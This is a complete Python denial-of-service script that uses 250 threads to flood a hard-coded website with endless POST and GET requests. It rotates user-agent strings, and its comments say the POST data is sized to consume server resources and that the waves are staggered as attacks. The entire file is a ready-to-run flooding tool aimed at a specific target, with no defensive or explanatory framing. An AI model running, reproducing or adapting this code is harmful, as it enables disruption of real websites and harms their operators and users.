import requests
import threading
from random import choice
from time import sleep

# List of user agents to rotate through
user_agents = [
 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
 'Mozilla/5.0 (Windows NT 6.1; WOW64; rv:77.0) Gecko/20100101 Firefox/77.0',
 'Mozilla/5.0 (Macintosh; Intel Mac OS X 11_4) AppleWebKit/537.77 (KHTML, like Gecko) Version/12.1 Safari/537.77'
]

def ddos_post(url):
    while True:
        try:
            ua = choice(user_agents)
            payload = {'key': 'a', 'value': 'b' * 1024}  # Large POST data to consume server resources
            response = requests.post(url, headers={'User-Agent': ua}, data=payload)
            print(f"POST Sent to {url}. Status: {response.status_code}")
        except Exception as e:
            print(f"Error: {e}")
            sleep(1)

def ddos_get(url):
    while True:
        try:
            ua = choice(user_agents)
            response = requests.get(url, headers={'User-Agent': ua})
            print(f"GET Sent to {url}. Status: {response.status_code}")
        except Exception as e:
            print(f"Error: {e}")
            sleep(1)

# Set URL and number of threads for each attack type
url = "https://www.rav1.in/"
post_threads = 50
get_threads = 200

# Start POST threads
for _ in range(post_threads):
 t = threading.Thread(target=ddos_post, args=(url,))
 t.start()

# Start GET threads after a delay to stagger attacks
sleep(30)
for _ in range(get_threads):
 t2 = threading.Thread(target=ddos_get, args=(url,))
 t2.start()